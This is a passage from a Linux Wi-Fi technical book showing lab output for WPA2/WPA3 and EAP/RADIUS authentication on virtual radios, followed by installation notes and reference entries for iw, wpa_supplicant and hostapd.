> **EAP-MD5** on Wi-Fi, and **PEAP/TTLS-MSCHAPv2 without server-certificate
> validation**. Phase out WPA2-only where WPA3 is possible, and plain WPA2/WPA3
> *transition* modes once the legacy clients are gone. Move UDP RADIUS behind
> RadSec, and require Message-Authenticator (§18.10.9).

## 13.12 In the lab: association and EAP on mac80211_hwsim

All of this is reproducible on the virtual-radio lab (Chapter 15; honest
limits in `lab/wifi-env.sh`). The helper `examples/auth/run.sh`
(`make lab EX="auth"`) runs on two `mac80211_hwsim` radios — `wlan0` = AP /
authenticator (hostapd), `wlan1` = station (wpa_supplicant) — and writes
`results/auth-*.txt`. Certificates are a throw-away **test** PKI from
`examples/auth/gen-certs.sh` (`examples/auth/pki/`, clearly labelled, never
real). What is **demonstrated** on hwsim: WPA2-PSK, WPA3-SAE, EAP-TLS,
PEAP-MSCHAPv2, the full FreeRADIUS chain, and **WPS-PBC onboarding** (its own
demo in §13.4.1, `examples/auth/auth-wps.sh`). What is **described, not run**:
real Active Directory/Kerberos backends, carrier SIM (EAP-SIM/AKA'), DPP
onboarding, Passpoint, and any WPS PIN crack (§18) — no second device, no SIM,
no AD in the lab.

**Personal: the negotiated AKM.** WPA2-PSK and WPA3-SAE, from
`results/auth-psk-sae.txt`:

```text
# WPA2-PSK (station view, then the AP's selected suites)
key_mgmt=WPA2-PSK          pairwise_cipher=CCMP    wpa_state=COMPLETED
AKMSuiteSelector=00-0f-ac-2                 # PSK
dot11RSNAStatsSelectedPairwiseCipher=00-0f-ac-4   # CCMP
# WPA3-SAE
key_mgmt=SAE   pmf=2   sae_group=19   wpa_state=COMPLETED
```

PSK = AKM `00-0F-AC:2` and CCMP = cipher `00-0F-AC:4` are confirmed on the air;
SAE negotiates PMF-required (`pmf=2`) and group 19 (P-256).

**Enterprise EAP-TLS (hostapd integrated EAP server).** No external RADIUS:
`eap_server=1` with the test server cert; the client presents the test client
cert. From `results/auth-eap-tls.txt`:

```text
# station
key_mgmt=WPA2/IEEE 802.1X/EAP   suppPortStatus=Authorized   EAP state=SUCCESS
selectedMethod=13 (EAP-TLS)     EAP TLS cipher=ECDHE-RSA-AES256-GCM-SHA384
# authenticator (hostapd -dd): the MSK, then the PMK and 4-way handshake
EAP-TLS: Derived key - hexdump(len=64): e4 4a c9 76 64 e9 fe ed ...
CTRL-EVENT-EAP-SUCCESS 02:00:00:00:01:00
WPA_PTK entering state INITPMK            # MSK -> PMK
WPA: PTK derivation using PRF(SHA1)
IEEE 802.1X: authorizing port
```

The 64-octet "Derived key" is the MSK of §13.5; hostapd takes its first 256 bits
as the PMK (`INITPMK`) and runs the 4-way handshake — the exact convergence of
enterprise and personal at the PMK.

**Enterprise PEAP-MSCHAPv2.** Same AP config; the client sends a username and
password through the TLS tunnel and **validates the server certificate**. From
`results/auth-peap.txt`:

```text
selectedMethod=25 (EAP-PEAP)   EAP-PEAPv1 Phase2 method=MSCHAPV2
CTRL-EVENT-EAP-PEER-CERT depth=1 subject='/O=Wi-Fi Lab TEST/CN=Wi-Fi Lab Test CA'
```

The `CTRL-EVENT-EAP-PEER-CERT` line is the server-cert validation that makes
PEAP safe; omitting `ca_cert` is the mistake that enables EAP evil-twin attacks
(§18.6).

**The full RADIUS chain (FreeRADIUS).** FreeRADIUS is not in the base image, so
`examples/auth/radius-setup.sh` installs it in a throw-away `wifi-auth-`
container, configures it from `examples/auth/radius/`, and boots the VM to run
`examples/auth/radius-run.sh`: hostapd now points `auth_server_addr=127.0.0.1`
and relays EAP to FreeRADIUS. From `results/auth-radius.txt`:

```text
# PAP sanity check
radtest bob test 127.0.0.1 0 testing123
  -> Received Access-Accept ... Message-Authenticator = 0x...
# PEAP-MSCHAPv2 via RADIUS: the Access-Accept carries the MSK as MS-MPPE keys
(12) Sent Access-Accept Id 11 ... length 177
     MS-MPPE-Recv-Key = 0xbe727ed6600ccedf9a1168829251def7...
     MS-MPPE-Send-Key = 0xcb2923ff134994fd18d0e8f6b4d9a8a0...
# the AP consumes them and derives the PMK
hostapd: RADIUS message: code=2 (Access-Accept) identifier=11 length=177
         MS-MPPE-Send-Key - hexdump(len=32): [REMOVED]
# station
key_mgmt=WPA2/IEEE 802.1X/EAP   EAP state=SUCCESS   selectedMethod=25 (EAP-PEAP)
```

`MS-MPPE-Recv-Key`/`MS-MPPE-Send-Key` in the Access-Accept are the MSK halves of
§13.7; hostapd combines them into the PMK and runs the 4-way handshake. This is
the complete enterprise path — supplicant → EAPOL → authenticator → RADIUS →
server → MSK → PMK — end to end on virtual radios, with only test credentials.

## 13.13 Installation and configuration (see §14)

Package names, key files and the secrets-hygiene warning for all of the above
live in §14. Every file that stores a PSK, passphrase, EAP password, client key
or RADIUS shared secret is a secret: mode 600, never committed, never shared in a
config or a capture.

# 14. Installation and Configuration

```sh
# Debian/Ubuntu
apt install iw wireless-regdb wpasupplicant hostapd network-manager linux-firmware
# Fedora
dnf install iw wireless-regdb wpa_supplicant hostapd NetworkManager-wifi linux-firmware
# Arch
pacman -S iw wireless-regdb wpa_supplicant hostapd networkmanager linux-firmware
# iwd as an alternative supplicant
apt install iwd   # then: systemctl enable --now iwd; and point NM at it if desired
```

Key files and state:

| Path | Holds |
|---|---|
| `/etc/wpa_supplicant/wpa_supplicant-wlan0.conf` | per-interface network blocks (secrets) |
| `/var/lib/iwd/*.psk`, `*.8021x` | iwd stored networks (secrets) |
| `/etc/hostapd/hostapd.conf` | AP configuration (secret passphrase) |
| `/etc/NetworkManager/system-connections/*.nmconnection` | NM profiles (secrets, mode 600) |
| `/lib/firmware/` | chip firmware (`linux-firmware`) |
| kernel regdb + `/etc/conf.d/wireless-regdom` | regulatory domain |

::: warning
Every file above that stores a PSK, passphrase or EAP password is a secret: keep
it mode 600, never commit it, and never share a config or a capture that contains
a handshake or key.
:::


# 15. Tool Reference

This chapter is the working catalogue of command-line tools for Wi-Fi on Linux,
with **real output captured in a lab** of virtual radios (`mac80211_hwsim`, see
§15.13): an access point and one or more stations that scan, authenticate and
run the WPA2, WPA3-SAE and OWE handshakes over a software medium — no hardware,
no RF. Each tool entry says what it is for, which kernel/daemon interface it
speaks, which package ships it, whether it is current or deprecated, and shows
its commands grouped by task. The dense one-page refcards are in **Annex B**;
this chapter is the explanation behind them. Anything that genuinely needs real
hardware (true RSSI, DFS radar, PHY bitrates) is labelled *not reproducible in
the lab*.

Most of these tools need `CAP_NET_ADMIN` (root). The capture/injection and
security tools of §15.10 and §15.12 are for networks you own or are authorized
to assess.

## 15.1 The landscape: which tool speaks to what

A Wi-Fi interface on Linux is driven through four interfaces, and every tool is
a client of one of them:

| Interface | What it is | Tools that use it |
|---|---|---|
| **nl80211** (generic netlink) | the modern kernel control API exposed by cfg80211 | `iw`, `wpa_supplicant`, `hostapd`, `iwd`, NetworkManager, the C/Go/Rust examples |
| **D-Bus** | user-space service APIs on top of nl80211 | `iwctl`→iwd, `nmcli`→NetworkManager, `wpa_cli -u`→wpa_supplicant |
| **WEXT** (Wireless Extensions, ioctl) | the legacy pre-2007 API; read-only shim today | `iwconfig`, `iwlist`, `iwspy`, `iwpriv` (deprecated) |
| **sysfs / debugfs** | per-phy/per-netdev state the kernel exports as files | `ethtool`, `cat`/`ls` by hand, `rfkill` (via `/dev/rfkill` + sysfs) |

The daemons (`wpa_supplicant`, `hostapd`, `iwd`, NetworkManager) talk nl80211 to
the kernel and offer a control channel of their own (a UNIX socket or D-Bus) so a
CLI can drive them. `iw` is the exception: it is a thin, stateless front end that
speaks nl80211 directly with no daemon.

### Choosing a tool (task → tool)

| Task | Reach for | Notes |
|---|---|---|
| Inspect a phy/interface, scan, dump stations | `iw` | the universal nl80211 CLI |
| Join a network, headless/scripted | `wpa_supplicant` + `wpa_cli`, or `iwd` + `iwctl` | pick one supplicant |
| Join a network, desktop/laptop | `nmcli` / `nmtui` (NetworkManager) | manages supplicant + DHCP + DNS |
| Run an access point / authenticator | `hostapd` + `hostapd_cli` | WPA2/WPA3/OWE, 802.1X |
| Turn the radio on/off | `rfkill` | soft and hard blocks |
| Set/inspect the regulatory domain | `iw reg` | kernel-internal regdb; `crda` is gone |
| Identify the chipset/driver/firmware | `ethtool -i`, `lspci -k`, sysfs | — |
| Capture/monitor frames | monitor vif + `tcpdump`/`tshark`, `airmon-ng` | Chapter 17 |
| Craft/inject frames | Scapy, `aireplay-ng`, `mdk4` | Chapters 17–19, authorized only |
| Audit/attack your own network | aircrack-ng, `hcxdumptool`, `bettercap`, `kismet` | Chapters 18–19 |

### A short timeline of the tooling

| Era | Change |
|---|---|
| pre-2007 | Wireless Extensions (`iwconfig`/`iwlist`) + WEP; HostAP/`wlan-ng` |
| 2007–2008 | **nl80211/cfg80211** lands; `iw` written to replace WEXT |
| 2008–2012 | `crda` + `wireless-regdb` for regulatory; mac80211 SoftMAC everywhere |
| 2012 | `wpa_supplicant`/`hostapd` 1.0; NetworkManager matures |
| 2015 | Linux 4.15: **in-kernel regdb**, `crda` obsoleted |
| 2018 | **WPA3/SAE, OWE, PMF** in `wpa_supplicant`/`hostapd` 2.7; `iwd` 1.0 (Intel) |
| 2019–2021 | NetworkManager gains an **iwd backend**; Wi-Fi 6 (HE) |
| 2024–2026 | `wpa_supplicant`/`hostapd` **2.11** (Wi-Fi 6E/7, HE/EHT); `iwd` 3.x; Wi-Fi 7 (EHT) |

The lab in this chapter ran these versions (Debian trixie packages):

```text
lab kernel:   7.3.8
iw:           iw version 6.9
wpa_supplicant: wpa_supplicant v2.10
hostapd:      hostapd v2.10
iwd:          3.8
NetworkManager: 1.52.1
qemu:         QEMU emulator version 10.0.13 (Debian 1:10.0.13+ds-0+deb13u1)
virtme-ng:    virtme-ng 1.42
distribution: Debian GNU/Linux 13 (trixie)
host CPUs:    16
```

Debian trixie ships `wpa_supplicant`/`hostapd` **2.10**; the 2.11 release this
edition targets adds Wi-Fi 6E/7 (HE/EHT) tuning and newer EAP methods, but the
WPA2, WPA3-SAE, OWE and PMF behaviour shown throughout this chapter is present
in both. `iw` is 6.9, `iwd` 3.8, NetworkManager 1.52.

## 15.2 `iw` — the nl80211 command-line front end

**Purpose.** The primary tool for everything a radio does: enumerate PHYs and
interfaces, read hardware capabilities, scan, connect to open/WEP networks, set
the interface type (managed/monitor/mesh/AP), change channel and TX power, query
and set the regulatory domain, dump stations and surveys, and watch events.
**Interface:** nl80211 (generic netlink) directly — no daemon. **Package:** `iw`
(Debian/Ubuntu/Fedora/Arch all call it `iw`). **Status:** current; the reference
nl80211 client, maintained with the kernel. It replaces the entire WEXT toolset
(§15.9).

`iw` has no state of its own: for anything past association (the 4-way
handshake, WPA/WPA3 keys, EAP) you need a supplicant (§15.3–15.5). `iw` itself
can only do **open** and (legacy) WEP connections.

### Command groups

| Group | Commands |
|---|---|
| Enumerate | `iw dev`, `iw phy`, `iw list` |
| Capabilities | `iw phy <phy> info`, `iw phy <phy> channels` |
| Interface | `iw phy <phy> interface add/del`, `iw dev <if> set type {managed\|monitor\|mesh\|__ap}` |
| Scan | `iw dev <if> scan [trigger\|dump]` |
| Link/stations | `iw dev <if> link`, `iw dev <if> station dump`, `iw dev <if> survey dump` |
| Channel/power | `iw dev <if> set channel/freq`, `iw dev <if> set txpower` |
| Regulatory | `iw reg get`, `iw reg set <CC>` (see §15.8) |
| Mesh/P2P/FTM | `iw dev <if> mesh join`, `iw dev <if> mpath dump`, FTM (`measurement`) |
| Events | `iw event [-t] [-f]` |

### In the lab

The script enumerates the two virtual radios, reads `phy0`'s capabilities and
the regulatory domain, starts a WPA2 AP on `wlan0`, then scans, associates and
dumps the link and station tables from `wlan1`:

<!-- include-code: shell ../examples/tools/10-iw.sh -->

```text
### enumerate radios and interfaces
$ iw dev
phy#1
	Interface wlan1
		ifindex 3
		wdev 0x100000001
		addr 02:00:00:00:01:00
		type managed
		txpower 20.00 dBm
		multicast TXQ:
			qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcol	tx-bytes	tx-packets
			0	0	0	0	0	0	0	0		0
phy#0
	Interface wlan0
		ifindex 2
		wdev 0x1
		addr 02:00:00:00:00:00
		type managed
		txpower 20.00 dBm
		multicast TXQ:
			qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcol	tx-bytes	tx-packets
			0	0	0	0	0	0	0	0		0
$ iw phy phy0 info | sed -n "1,40p"
Wiphy phy0
	wiphy index: 0
	max # scan SSIDs: 4
	max scan IEs length: 2095 bytes
	max # sched scan SSIDs: 0
	max # match sets: 0
	Retry short limit: 7
	Retry long limit: 4
	Coverage class: 0 (up to 0m)
	Device supports RSN-IBSS.
	Device supports AP-side u-APSD.
	Device supports T-DLS.
	Supported Ciphers:
		* WEP40 (00-0f-ac:1)
		* WEP104 (00-0f-ac:5)
		* TKIP (00-0f-ac:2)
		* CCMP-128 (00-0f-ac:4)
		* CCMP-256 (00-0f-ac:10)
		* GCMP-128 (00-0f-ac:8)
		* GCMP-256 (00-0f-ac:9)
		* CMAC (00-0f-ac:6)
		* CMAC-256 (00-0f-ac:13)
		* GMAC-128 (00-0f-ac:11)
		* GMAC-256 (00-0f-ac:12)
	Available Antennas: TX 0 RX 0
	Supported interface modes:
		 * IBSS
		 * managed
		 * AP
		 * AP/VLAN
		 * monitor
		 * mesh point
		 * P2P-client
		 * P2P-GO
		 * P2P-device
		 * outside context of a BSS
	Band 1:
		Capabilities: 0x13fe
			HT20/HT40
			SM Power Save disabled

### regulatory domain
$ iw reg get
global
country 00: DFS-UNSET
	(755 - 928 @ 2), (N/A, 20), (N/A), PASSIVE-SCAN
	(2402 - 2472 @ 40), (N/A, 20), (N/A)
	(2457 - 2482 @ 20), (N/A, 20), (N/A), AUTO-BW, PASSIVE-SCAN
	(2474 - 2494 @ 20), (N/A, 20), (N/A), NO-OFDM, PASSIVE-SCAN
	(5170 - 5250 @ 80), (N/A, 20), (N/A), AUTO-BW, PASSIVE-SCAN
	(5250 - 5330 @ 80), (N/A, 20), (0 ms), DFS, AUTO-BW, PASSIVE-SCAN
	(5490 - 5730 @ 160), (N/A, 20), (0 ms), DFS, PASSIVE-SCAN
	(5735 - 5835 @ 80), (N/A, 20), (N/A), PASSIVE-SCAN
	(57240 - 63720 @ 2160), (N/A, 0), (N/A)


### bring up an AP on wlan0, then scan from wlan1
[wifi_ap: wpa2 AP 'lab-iw' on wlan0, channel 6]
$ iw dev wlan1 scan | sed -n "1,30p"
BSS 02:00:00:00:00:00(on wlan1)
	last seen: 2.810s [boottime]
	TSF: 2810344 usec (0d, 00:00:02)
	freq: 2437.0
	beacon interval: 100 TUs
	capability: ESS Privacy ShortSlotTime (0x0411)
	signal: -30.00 dBm
	last seen: 0 ms ago
	Information elements from Probe Response frame:
	SSID: lab-iw
	Supported rates: 1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0
	DS Parameter set: channel 6
	ERP: Barker_Preamble_Mode
	Extended supported rates: 24.0 36.0 48.0 54.0
	RSN:	 * Version: 1
		 * Group cipher: CCMP
		 * Pairwise ciphers: CCMP
		 * Authentication suites: PSK
		 * Capabilities: 16-PTKSA-RC 1-GTKSA-RC (0x000c)
	Supported operating classes:
		 * current operating class: 81
	HT capabilities:
		Capabilities: 0x0c
			HT20
			SM Power Save disabled
			No RX STBC
			Max AMSDU length: 3839 bytes
			No DSSS/CCK HT40
		Maximum RX AMPDU length 65535 bytes (exponent: 0x003)
		Minimum RX AMPDU time spacing: 8 usec (0x06)

### associate wlan1 and inspect the link
[wifi_sta: wlan1 associated to 'lab-iw' (wpa2)]
$ iw dev wlan1 link
Connected to 02:00:00:00:00:00 (on wlan1)
	SSID: lab-iw
	freq: 2437.0
	RX: 1020 bytes (13 packets)
	TX: 608 bytes (6 packets)
	signal: -30 dBm
	rx bitrate: 1.0 MBit/s
	tx bitrate: 13.0 MBit/s MCS 8
	bss flags: short-slot-time
	dtim period: 2
	beacon int: 100
$ iw dev wlan1 station dump
Station 02:00:00:00:00:00 (on wlan1)
	inactive time:	139 ms
	rx bytes:	1020
	rx packets:	13
	tx bytes:	608
	tx packets:	6
	tx retries:	0
	tx failed:	0
	beacon loss:	0
	beacon rx:	2
	rx drop misc:	1
	signal:  	-30 dBm
	signal avg:	-30 dBm
	beacon signal avg:	-30 dBm
	tx bitrate:	13.0 MBit/s MCS 8
	tx duration:	0 us
	rx bitrate:	1.0 MBit/s
	rx duration:	0 us
	expected throughput:	11.273Mbps
	authorized:	yes
	authenticated:	yes
	associated:	yes
	preamble:	long
	WMM/WME:	yes
	MFP:		no
	TDLS peer:	no
	DTIM period:	2
	beacon interval:100
	short slot time:yes
	connected time:	0 seconds
	associated at [boottime]:	15.459s
	associated at:	1796839402751 ms
	current time:	1796839402914 ms
$ iw dev wlan0 station dump
Station 02:00:00:00:01:00 (on wlan0)
	... (the AP's symmetric view of the same peer: signal, rates, counters)
$ iw dev wlan1 survey dump
Survey data from wlan1
	frequency:			2412 MHz
	noise:				-92 dBm
	channel active time:		62 ms
	channel busy time:		7 ms
Survey data from wlan1
	frequency:			2417 MHz
	noise:				-92 dBm
	channel active time:		62 ms
	channel busy time:		7 ms
Survey data from wlan1
	frequency:			2422 MHz
	noise:				-92 dBm
	channel active time:		62 ms
	channel busy time:		7 ms
	... (survey data continues for every supported channel)
### interface type and a dedicated monitor vif
$ iw dev wlan1 info
Interface wlan1
	ifindex 3
	wdev 0x100000001
	addr 02:00:00:00:01:00
	ssid lab-iw
	type managed
	wiphy 1
	channel 6 (2437 MHz), width: 20 MHz, center1: 2437 MHz
	txpower 20.00 dBm
	multicast TXQ:
		qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcol	tx-bytes	tx-packets
		0	0	0	0	0	0	0	0		0
$ ip link set mon1 up
$ iw dev mon1 info
Interface mon1
	ifindex 5
	wdev 0x100000003
	addr 02:00:00:00:01:00
	type monitor
	wiphy 1
	txpower 20.00 dBm
$ iw dev mon1 del

### low-level: nl80211 events captured during a scan on wlan1
$ sed -n "1,8p" /tmp/wifi/events.txt
1796839403.640545: wlan1 (phy #1): scan started
```

Notes on the output. On `mac80211_hwsim` the `station dump` shows the full set of
counters (packets, bytes, signal, negotiated MCS) but **the signal is a fixed,
synthetic value and the bitrates are emulated** — they prove the plumbing, not
link quality. `iw event` is the generic-netlink multicast feed every daemon also
subscribes to; the scan here fires `scan started` / `new scan results`.

## 15.3 `wpa_supplicant`, `wpa_cli`, `wpa_passphrase`

**Purpose.** `wpa_supplicant` is the station-side daemon that performs
authentication and key management: WPA2-PSK, **WPA3-SAE**, **OWE**, and
802.1X/EAP (Enterprise), plus roaming. **Interface:** nl80211 to the kernel; a
UNIX control socket (`ctrl_interface=`) or D-Bus (`-u`) for clients.
**Package:** `wpasupplicant` (Debian/Ubuntu), `wpa_supplicant` (Fedora/Arch).
**Status:** current (2.11); the de-facto supplicant and NetworkManager's default
backend.

`wpa_cli` is its interactive/scriptable client; `wpa_passphrase` is a one-shot
helper that turns an SSID+passphrase into a hashed PSK `network={}` block.

### The config file

A minimal station config is a `ctrl_interface` line plus one or more
`network={}` blocks. The security of a network is chosen by `key_mgmt`:

| `key_mgmt` | Meaning | Extra keys |
|---|---|---|
| `NONE` | open (or static WEP) | `wep_key0=…` for WEP |
| `WPA-PSK` | WPA2 Personal | `psk="…"` or 64-hex |
| `SAE` | WPA3 Personal | `psk="…"`, `ieee80211w=2` |
| `OWE` | enhanced open | `ieee80211w=2` |
| `WPA-EAP` | Enterprise (802.1X) | `eap=`, `identity=`, `password=`, … |
| `FT-PSK`/`FT-SAE`/`FT-EAP` | 802.11r fast transition | add to the base mode |

`ieee80211w` selects PMF (management-frame protection): `0` off, `1` optional,
`2` required. `proto=RSN` (WPA2/3) vs `WPA` (old WPA1). `wpa_passphrase`
pre-computes the PSK so the plaintext passphrase need not be stored.

### wpa_cli commands (grouped)

| Group | Commands |
|---|---|
| Discover | `scan`, `scan_results`, `bss <n>` |
| Networks | `list_networks`, `add_network`, `set_network <id> <k> <v>`, `select_network`, `enable/disable_network`, `remove_network` |
| State | `status [verbose]`, `list_interfaces`, `signal_poll`, `mib` |
| Control | `reconfigure`, `reassociate`, `reattach`, `disconnect`, `terminate`, `save_config` |
| WPS/SAE | `wps_pbc`, `wps_pin`, `sae_groups` |

### In the lab

`wpa_passphrase` first, then a full WPA2-PSK association driven entirely through
`wpa_cli`:

<!-- include-code: shell ../examples/tools/20-wpa-supplicant.sh -->

```text
### wpa_passphrase: generate a hashed PSK network block
$ wpa_passphrase lab-wpa2 labpass123
network={
	ssid="lab-wpa2"
	#psk="labpass123"
	psk=3fa47f1eabbf0f0823d862b99ba876176f23302324302ed7b6dfcd16c0949964
}

### the station config we will use
$ cat /tmp/wifi/sta.conf
ctrl_interface=/run/wpa_supplicant
update_config=1
network={
        ssid="lab-wpa2"
        key_mgmt=WPA-PSK
        psk="labpass123"
        ieee80211w=1
}

### start the AP, then wpa_supplicant on wlan1
[wifi_ap: wpa2 AP 'lab-wpa2' on wlan0, channel 6]
$ wpa_supplicant -B -i wlan1 -c /tmp/wifi/sta.conf
Successfully initialized wpa_supplicant

### wpa_cli: scan, results, status, list_networks
$ wpa_cli -i wlan1 scan
OK
$ wpa_cli -i wlan1 scan_results
bssid / frequency / signal level / flags / ssid
02:00:00:00:00:00	2437	-30	[WPA2-PSK-CCMP][ESS]	lab-wpa2
$ wpa_cli -i wlan1 status
bssid=02:00:00:00:00:00
freq=2437
ssid=lab-wpa2
id=0
mode=station
wifi_generation=4
pairwise_cipher=CCMP
group_cipher=CCMP
key_mgmt=WPA2-PSK
wpa_state=COMPLETED
p2p_device_address=42:00:00:00:01:00
address=02:00:00:00:01:00
uuid=572cf82f-c957-5653-9b16-b5cfb298abf1
$ wpa_cli -i wlan1 list_networks
network id / ssid / bssid / flags
0	lab-wpa2	any	[CURRENT]

### add/select a second network at run time, then reconfigure
$ wpa_cli -i wlan1 add_network
1
$ wpa_cli -i wlan1 set_network 1 ssid "lab-open"
OK
$ wpa_cli -i wlan1 set_network 1 key_mgmt NONE
OK
$ wpa_cli -i wlan1 list_networks
network id / ssid / bssid / flags
0	lab-wpa2	any	[CURRENT]
1	lab-open	any	[DISABLED]
$ wpa_cli -i wlan1 remove_network 1
OK
$ wpa_cli -i wlan1 save_config
OK

### MIB / signal poll
$ wpa_cli -i wlan1 signal_poll
RSSI=-30
LINKSPEED=130
NOISE=-92
FREQUENCY=2437
WIDTH=20 MHz
CENTER_FRQ1=2437
AVG_RSSI=-30
AVG_BEACON_RSSI=-30
$ wpa_cli -i wlan1 terminate
OK
```

### WPA3-SAE and OWE

The modern key_mgmt modes behave identically from the operator's seat — only
`key_mgmt` and the mandatory `ieee80211w=2` change. Here the same supplicant
associates with a WPA3-SAE AP and then an OWE AP, with the negotiated ciphers
read back from `status`:

<!-- include-code: shell ../examples/tools/25-wpa3-owe.sh -->

```text
============================================================
### WPA3-SAE (Personal): SAE handshake + CCMP + PMF
============================================================
[wifi_ap: wpa3 AP 'lab-wpa3' on wlan0, channel 6]
[wifi_sta: wlan1 associated to 'lab-wpa3' (wpa3)]
$ wpa_cli -i wlan1 status | grep -E "wpa_state|key_mgmt|pairwise_cipher|group_cipher|pmf|mgmt_group"
pairwise_cipher=CCMP
group_cipher=CCMP
key_mgmt=SAE
pmf=2
mgmt_group_cipher=BIP
wpa_state=COMPLETED
$ iw dev wlan1 link
Connected to 02:00:00:00:00:00 (on wlan1)
	SSID: lab-wpa3
	freq: 2437.0
	RX: 1071 bytes (13 packets)
	TX: 784 bytes (7 packets)
	signal: -30 dBm
	rx bitrate: 1.0 MBit/s
	tx bitrate: 13.0 MBit/s MCS 8
	bss flags: short-slot-time
	dtim period: 2
	beacon int: 100
--- AP side: the associated SAE station ---
$ hostapd_cli -i wlan0 all_sta
02:00:00:00:01:00
flags=[AUTH][ASSOC][AUTHORIZED][SHORT_PREAMBLE][WMM][MFP][HT]
aid=1
capability=0x430
listen_interval=5
supported_rates=02 04 0b 16 0c 12 18 24 30 48 60 6c
timeout_next=NULLFUNC POLL
dot11RSNAStatsSTAAddress=02:00:00:00:01:00
dot11RSNAStatsVersion=1
dot11RSNAStatsSelectedPairwiseCipher=00-0f-ac-4
dot11RSNAStatsTKIPLocalMICFailures=0
dot11RSNAStatsTKIPRemoteMICFailures=0
wpa=2
AKMSuiteSelector=00-0f-ac-8
hostapdWPAPTKState=11
hostapdWPAPTKGroupState=0
rx_packets=9
tx_packets=6
rx_bytes=688
tx_bytes=740
inactive_msec=80
signal=-30
rx_rate_info=130 mcs 8
tx_rate_info=10
ht_mcs_bitmask=ffff0000000000000000
connected_time=0
sae_group=19
sae_rejected_groups=
supp_op_classes=5151525354737475767778797a7b7c7d7e7f808182
ht_caps_info=0x13fe
ext_capab=04004a0201404040000120

============================================================
### OWE (enhanced open): unauthenticated but encrypted
============================================================
[wifi_ap: owe AP 'lab-owe' on wlan0, channel 6]
[wifi_sta: wlan1 associated to 'lab-owe' (owe)]
$ wpa_cli -i wlan1 status | grep -E "wpa_state|key_mgmt|pairwise_cipher|group_cipher|pmf"
pairwise_cipher=CCMP
group_cipher=CCMP
key_mgmt=OWE
pmf=2
mgmt_group_cipher=BIP
wpa_state=COMPLETED
$ hostapd_cli -i wlan0 all_sta
02:00:00:00:01:00
flags=[AUTH][ASSOC][AUTHORIZED][SHORT_PREAMBLE][WMM][MFP][HT]
aid=1
capability=0x430
listen_interval=5
supported_rates=02 04 0b 16 0c 12 18 24 30 48 60 6c
timeout_next=NULLFUNC POLL
dot11RSNAStatsSTAAddress=02:00:00:00:01:00
dot11RSNAStatsVersion=1
dot11RSNAStatsSelectedPairwiseCipher=00-0f-ac-4
dot11RSNAStatsTKIPLocalMICFailures=0
dot11RSNAStatsTKIPRemoteMICFailures=0
wpa=2
AKMSuiteSelector=00-0f-ac-18
hostapdWPAPTKState=11
hostapdWPAPTKGroupState=0
rx_packets=7
tx_packets=5
rx_bytes=660
tx_bytes=615
inactive_msec=229
signal=-30
rx_rate_info=130 mcs 8
tx_rate_info=10
ht_mcs_bitmask=ffff0000000000000000
connected_time=0
supp_op_classes=5151525354737475767778797a7b7c7d7e7f808182
ht_caps_info=0x13fe
ext_capab=04004a0201404040000120
```

PMF (`pmf=2`, `mgmt_group_cipher=BIP-…`) is present in both — it is mandatory for
SAE and OWE. The 4-way handshake, the SAE commit/confirm exchange and the OWE
Diffie-Hellman all complete on `mac80211_hwsim`: the cipher negotiation and key
installation are real; only the radio is virtual.

The D-Bus interface (`fi.w1.wpa_supplicant1`, started with `wpa_supplicant -u`)
exposes the same operations to programs; NetworkManager (§15.6) is its biggest
client.

## 15.4 `hostapd` and `hostapd_cli`

**Purpose.** `hostapd` turns a radio into an **access point** and 802.1X
**authenticator**: it beacons, accepts associations, runs the AP side of the
WPA2/WPA3/OWE handshakes, and can bridge or route clients. **Interface:**
nl80211; a UNIX control socket (and D-Bus) for `hostapd_cli`. **Package:**
`hostapd` everywhere. **Status:** current (2.11): HE (Wi-Fi 6) and EHT (Wi-Fi 7),
SAE, OWE, PMF.

### hostapd.conf — the settings that matter

| Area | Keys |
|---|---|
| Radio | `interface=`, `driver=nl80211`, `hw_mode={a\|g}`, `channel=`, `country_code=` |
| Width/gen | `ieee80211n=1`, `ieee80211ac=1`, `ieee80211ax=1`, `ieee80211be=1`, `ht_capab=`, `vht_oper_*`, `he_*`, `eht_*` |
| Identity | `ssid=`, `ignore_broadcast_ssid=` (hidden) |
| WPA2-PSK | `wpa=2`, `wpa_key_mgmt=WPA-PSK`, `rsn_pairwise=CCMP`, `wpa_passphrase=` |
| WPA3-SAE | `wpa_key_mgmt=SAE`, `ieee80211w=2`, `sae_password=`, `sae_pwe={0\|1\|2}` |
| WPA2/WPA3 mixed | `wpa_key_mgmt=WPA-PSK SAE`, `ieee80211w=1` |
| OWE | `wpa_key_mgmt=OWE`, `ieee80211w=2` |
| Enterprise | `ieee8021x=1`, `auth_server_addr=`, or built-in EAP |
| Bridging | `bridge=br0` |

`sae_pwe` picks the SAE password-element method: `0` hunting-and-pecking, `1`
hash-to-element (H2E), `2` both — H2E is the 2026 default for new deployments.

### hostapd_cli commands

| Group | Commands |
|---|---|
| State | `status`, `get_config`, `interface` |
| Stations | `all_sta`, `list_sta`, `sta <mac>`, `deauthenticate <mac>`, `disassociate <mac>` |
| Operations | `chan_switch <count> <freq> …` (CSA), `update_beacon`, `reload` (`reconf`) |
| WPS | `wps_pbc`, `wps_pin`, `wps_cancel` |

### In the lab

A WPA2-PSK AP with a real associated station, driven through `hostapd_cli` —
status, the station list, a channel-switch announcement, and a deauth:

<!-- include-code: shell ../examples/tools/30-hostapd.sh -->

```text
### the hostapd.conf the lab generates for a WPA2-PSK AP
[wifi_ap: wpa2 AP 'lab-ap' on wlan0, channel 6]
$ cat /tmp/wifi/hostapd-wlan0.conf
interface=wlan0
driver=nl80211
ctrl_interface=/var/run/hostapd
ctrl_interface_group=0
ssid=lab-ap
hw_mode=g
channel=6
ieee80211n=1
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=labpass123

### bring up a station so the AP has a client
[wifi_sta: wlan1 associated to 'lab-ap' (wpa2)]

### hostapd_cli: status, config, interfaces
$ hostapd_cli -i wlan0 status | sed -n "1,25p"
state=ENABLED
phy=phy0
freq=2437
num_sta_non_erp=0
num_sta_no_short_slot_time=0
num_sta_no_short_preamble=0
olbc=0
num_sta_ht_no_gf=0
num_sta_no_ht=0
num_sta_ht_20_mhz=0
num_sta_ht40_intolerant=0
olbc_ht=0
ht_op_mode=0x0
cac_time_seconds=0
cac_time_left_seconds=N/A
channel=6
edmg_enable=0
edmg_channel=0
secondary_channel=0
ieee80211n=1
ieee80211ac=0
ieee80211ax=0
beacon_int=100
dtim_period=2
